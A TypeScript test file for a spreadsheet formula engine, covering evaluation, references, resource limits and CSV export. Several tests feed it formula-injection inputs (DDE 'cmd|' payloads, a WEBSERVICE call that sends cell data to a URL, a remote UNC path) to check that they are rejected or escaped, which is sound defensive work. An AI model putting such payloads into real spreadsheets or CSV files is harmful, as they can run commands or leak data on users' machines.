import { describe, expect, it } from "vitest";

import { createEvaluator, dropSheetIn, FormulaError, literalValue, MAX_TEXT, plainFormula, renameSheetIn, shiftIn, valueText } from "./sheet-formula.ts";
import { csvField, type SheetTab } from "./sheet.ts";

const by = { kind: "person", id: "p" } as const;
function tab(id: string, name: string, cells: Record<string, string>, rows = 100, columns = 26): SheetTab {
  return { id, name, rows, columns, seq: 0, by, cells: Object.fromEntries(Object.entries(cells).map(([address, v]) => [address, { v, seq: 1, by }])) };
}
const values = (tabs: SheetTab[], tabId = tabs[0]!.id) => {
  const evaluator = createEvaluator(tabs, { today: () => Date.UTC(2026, 11, 24) });
  return (address: string) => valueText(evaluator.value(tabId, address));
};

describe("sheet formulas", () => {
  it("reads typed values as numbers, percents, dates, booleans or text", () => {
    expect(literalValue("12")).toBe(12);
    expect(literalValue("-3.5e2")).toBe(-350);
    expect(literalValue("12%")).toBe(0.12);
    expect(literalValue("2026-12-24")).toBe(46380);
    expect(literalValue("true")).toBe(true);
    expect(literalValue("'12")).toBe("12");
    expect(literalValue("hello")).toBe("hello");
    expect(literalValue("")).toBeNull();
  });

  it("computes arithmetic with the usual precedence", () => {
    const v = values([tab("t1", "Sheet1", { A1: "2", A2: "3", B1: "=A1+A2*4", B2: "=(A1+A2)*4", B3: "=-A1^2", B4: "=2^3^2", B5: "=A1&\" items\"", B6: "=50%*A2", B7: "=A1/0", B8: "=A1>A2" })]);
    expect([v("B1"), v("B2"), v("B3"), v("B4"), v("B5"), v("B6"), v("B7"), v("B8")]).toEqual(["14", "20", "4", "512", "2 items", "1.5", "#DIV/0!", "FALSE"]);
  });

  it("runs the listed functions over ranges, skipping text in cells", () => {
    const v = values([tab("t1", "Sheet1", {
      A1: "Item", A2: "apple", A3: "pear", A4: "apple", B1: "Cost", B2: "10", B3: "x", B4: "5.5",
      C1: "=SUM(B2:B4)", C2: "=AVERAGE(B:B)", C3: "=COUNT(B1:B4)", C4: "=COUNTA(A1:A9)", C5: "=SUMIF(A2:A4,\"apple\",B2:B4)",
      C6: "=COUNTIF(B2:B4,\">6\")", C7: "=VLOOKUP(\"pear\",A2:B4,2,FALSE)", C8: "=INDEX(A1:B4,4,2)", C9: "=MATCH(\"pear\",A1:A4,0)",
      D1: "=IF(C1>10,\"big\",\"small\")", D2: "=IFERROR(1/0,\"none\")", D3: "=ROUND(2.345,2)", D4: "=TEXTJOIN(\", \",TRUE,A2:A4)",
      D5: "=UPPER(LEFT(A2,3))", D6: "=YEAR(TODAY())", D7: "=NOPE(1)", D8: "=SUM(", D9: "=MAX(B2:B4)-MIN(B2:B4)",
    })]);
    expect([v("C1"), v("C2"), v("C3"), v("C4"), v("C5"), v("C6"), v("C7"), v("C8"), v("C9")]).toEqual(["15.5", "7.75", "2", "4", "15.5", "1", "x", "5.5", "3"]);
    expect([v("D1"), v("D2"), v("D3"), v("D4"), v("D5"), v("D6"), v("D7"), v("D8"), v("D9")]).toEqual(["big", "none", "2.35", "apple, pear, apple", "APP", "2026", "#NAME?", "#ERROR!", "4.5"]);
  });

  it("reads other tabs by name, quoted or not", () => {
    const v = values([tab("t1", "Sheet1", { A1: "=Data!B2*2", A2: "='My data'!A1+1", A3: "=Gone!A1" }), tab("t2", "Data", { B2: "21" }), tab("t3", "My data", { A1: "4" })]);
    expect([v("A1"), v("A2"), v("A3")]).toEqual(["42", "5", "#REF!"]);
  });

  it("answers #REF! for a loop, short or longer than one reach", () => {
    const loop: Record<string, string> = { A1: "=B1", B1: "=A1" };
    for (let row = 1; row <= 600; row++) loop[`C${row}`] = `=C${row === 600 ? 1 : row + 1}`;
    const v = values([tab("t1", "Sheet1", loop, 1000)]);
    expect(v("A1")).toBe("#REF!");
    expect(v("C1")).toBe("#REF!");
  });

  it("computes a chain of thousands of cells without a deep call stack", () => {
    const cells: Record<string, string> = { A5000: "1" };
    for (let row = 1; row < 5000; row++) cells[`A${row}`] = `=A${row + 1}+1`;
    expect(values([tab("t1", "Sheet1", cells, 5000)])("A1")).toBe("5000");
  });

  it("stops a formula that would take too long with #NUM!", () => {
    const cells: Record<string, string> = {};
    for (let row = 1; row <= 400; row++) cells[`A${row}`] = "=SUMIF(B1:Z5000,\">0\")";
    const evaluator = createEvaluator([tab("t1", "Sheet1", cells, 5000)]);
    const last = Array.from({ length: 400 }, (_, i) => evaluator.value("t1", `A${i + 1}`)).at(-1);
    expect(last).toBeInstanceOf(FormulaError);
    expect(String(last)).toBe("#NUM!");
  });

  it("moves references when rows or columns are inserted or deleted", () => {
    const rows = (formula: string, at: number, count: number) => shiftIn(formula, { here: "Sheet1", tab: "Sheet1", axis: "row", at, count });
    expect(rows("=A1+A5+$B$9", 2, 3)).toBe("=A1+A8+$B$12");
    expect(rows("=SUM(A2:A10)", 4, -2)).toBe("=SUM(A2:A8)");
    expect(rows("=SUM(A2:A10)", 1, -3)).toBe("=SUM(A2:A7)");
    expect(rows("=A3*2", 2, -1)).toBe("=#REF!*2");
    expect(rows("=SUM(A3:A4)", 2, -2)).toBe("=SUM(#REF!)");
    expect(rows("=SUM(B:B)", 0, 5)).toBe("=SUM(B:B)");
    const cols = shiftIn("=SUM(B:D)+Data!C1+C1", { here: "Sheet1", tab: "Sheet1", axis: "col", at: 2, count: 1 });
    expect(cols).toBe("=SUM(B:E)+Data!C1+D1");
    expect(shiftIn("=Data!C1+C1", { here: "Sheet1", tab: "Data", axis: "col", at: 0, count: 2 })).toBe("=Data!E1+C1");
  });

  it("follows a renamed tab and breaks references to a deleted one", () => {
    expect(renameSheetIn("=Data!A1+'data'!B2+A1", "Data", "My data")).toBe("='My data'!A1+'My data'!B2+A1");
    expect(dropSheetIn("=Data!A1+1", "data")).toBe("=#REF!+1");
  });

  it("matches * and ? in criteria without a regular expression, so a long pattern can't hold the server", () => {
    const long = "a".repeat(120);
    const started = Date.now();
    const v = values([tab("t1", "Sheet1", { A1: long, A2: "apple", A3: "apricot", A4: "Banana", B1: `=COUNTIF(A1:A4,"*a*a*a*a*a*a*b")`, B2: '=COUNTIF(A1:A4,"ap*")', B3: '=COUNTIF(A1:A4,"?anana")', B4: '=COUNTIF(A1:A4,"<>*a*")' })]);
    expect([v("B1"), v("B2"), v("B3"), v("B4")]).toEqual(["0", "2", "1", "0"]);
    expect(Date.now() - started).toBeLessThan(1_000);
  });

  it("caps text a formula makes, so doubling text can't fill the memory", () => {
    const cells: Record<string, string> = { A1: "x".repeat(1_000) };
    for (let row = 2; row <= 40; row++) cells[`A${row}`] = `=A${row - 1}&A${row - 1}`;
    const v = values([tab("t1", "Sheet1", { ...cells, B1: "=CONCAT(A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5)", B2: '=TEXTJOIN(",",TRUE,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5,A5)', B3: '=SUBSTITUTE(A5,"x","xxxxxxxxxx")', B4: '=SUBSTITUTE(A1,"x","yy")' }, 100)]);
    expect(v("A5")).toHaveLength(16_000);
    expect(v("A6")).toHaveLength(32_000);
    expect(v("A7")).toBe("#VALUE!");
    expect(v("A40")).toBe("#VALUE!");
    expect([v("B1"), v("B2"), v("B3")]).toEqual(["#VALUE!", "#VALUE!", "#VALUE!"]);
    expect(v("B4")).toHaveLength(2_000);
    expect(MAX_TEXT).toBe(32_767);
  });

  it("answers MIN and MAX over a big range, and refuses a formula nested too deep, without throwing", () => {
    const cells: Record<string, string> = {};
    for (let row = 1; row <= 5_000; row++) for (const col of ["A", "B", "C", "D", "E", "F", "G", "H", "I", "J", "K", "L", "M", "N", "O", "P", "Q", "R", "S", "T"]) cells[`${col}${row}`] = String(row);
    const v = values([tab("t1", "Sheet1", { ...cells, U1: "=MIN(A:T,A:T)", U2: "=MAX(A:T)", U3: `=${"-".repeat(300)}1`, U4: `=${"(".repeat(100)}1${")".repeat(100)}`, U5: "=-(-(1))" }, 5_000, 30)]);
    expect([v("U1"), v("U2"), v("U3"), v("U4"), v("U5")]).toEqual(["1", "5000", "#ERROR!", "#ERROR!", "1"]);
  });

  it("calls a formula plain only when Sheets computes it and it names only its own tabs", () => {
    const tabs = ["Sheet1", "Q1 plan"];
    expect(plainFormula("=SUM(A1:A3)+'Q1 plan'!B2", tabs)).toBe(true);
    expect(plainFormula("=sum(a1)", tabs)).toBe(true);
    expect(plainFormula('=WEBSERVICE("http://example.com/?"&B1)', tabs)).toBe(false);
    expect(plainFormula("=cmd|'/C calc'!A0", tabs)).toBe(false);
    expect(plainFormula("='\\\\host\\share\\[x.xlsx]S'!A1", tabs)).toBe(false);
    expect(plainFormula("=Other!A1", tabs)).toBe(false);
    expect(plainFormula("=HYPERLINK(\"http://x\")", tabs)).toBe(false);
    expect(plainFormula("=1+", tabs)).toBe(false);
    expect(plainFormula("=foo", tabs)).toBe(false);
  });

  it("keeps CSV fields that a spreadsheet would run as a formula as text, and plain numbers as numbers", () => {
    expect(csvField("=1+1")).toBe("'=1+1");
    expect(csvField("-1+cmd|'/C calc'!A0")).toBe("'-1+cmd|'/C calc'!A0");
    expect(csvField("+1 555 0100")).toBe("'+1 555 0100");
    expect(csvField("@SUM(A1)")).toBe("'@SUM(A1)");
    expect(csvField("-12.5")).toBe("-12.5");
    expect(csvField("+3e5")).toBe("+3e5");
    expect(csvField("a,b")).toBe('"a,b"');
  });

  it("computes a running total of long sums, which is deep on its left side, without an error", () => {
    const cells: Record<string, string> = { A1: "0", C1: "1" };
    for (let row = 2; row <= 1_000; row++) cells[`A${row}`] = `=A${row - 1}${"+C1".repeat(40)}`;
    const v = values([tab("t1", "Sheet1", cells, 1_000)]);
    expect(v("A1000")).toBe(String(999 * 40));
  });

  it("counts long text in text functions as work, so many copies of a long text stop with #NUM!", () => {
    const cells: Record<string, string> = { A1: "x".repeat(5_000), B1: "=A1&A1&A1&A1&A1&A1" };
    for (let row = 1; row <= 3_000; row++) cells[`C${row}`] = "=UPPER($B$1)";
    const v = values([tab("t1", "Sheet1", cells, 3_000)]);
    const shown = Array.from({ length: 3_000 }, (_, row) => v(`C${row + 1}`));
    expect(shown[0]).toHaveLength(30_000);
    expect(shown.at(-1)).toBe("#NUM!");
  });

  it("reads a long formula in one pass", () => {
    const formula = `=${Array.from({ length: 1_300 }, (_, i) => `A${i + 1}`).join("+")}`.slice(0, 3_999).replace(/\+?A?\d*$/, "");
    const started = Date.now();
    for (let i = 0; i < 200; i++) renameSheetIn(formula, "Sheet1", "Data");
    expect(Date.now() - started).toBeLessThan(2_000);
  });

  it("computes a long chain of cells whose formulas nest functions", () => {
    const cells: Record<string, string> = { A1: "0" };
    for (let row = 2; row <= 1_000; row++) cells[`A${row}`] = `=IF(TRUE,ROUND(IF(TRUE,ROUND(A${row - 1}+1,0),0),0),0)`;
    const v = values([tab("t1", "Sheet1", cells, 1_000)]);
    expect(v("A1000")).toBe("999");
  });
});

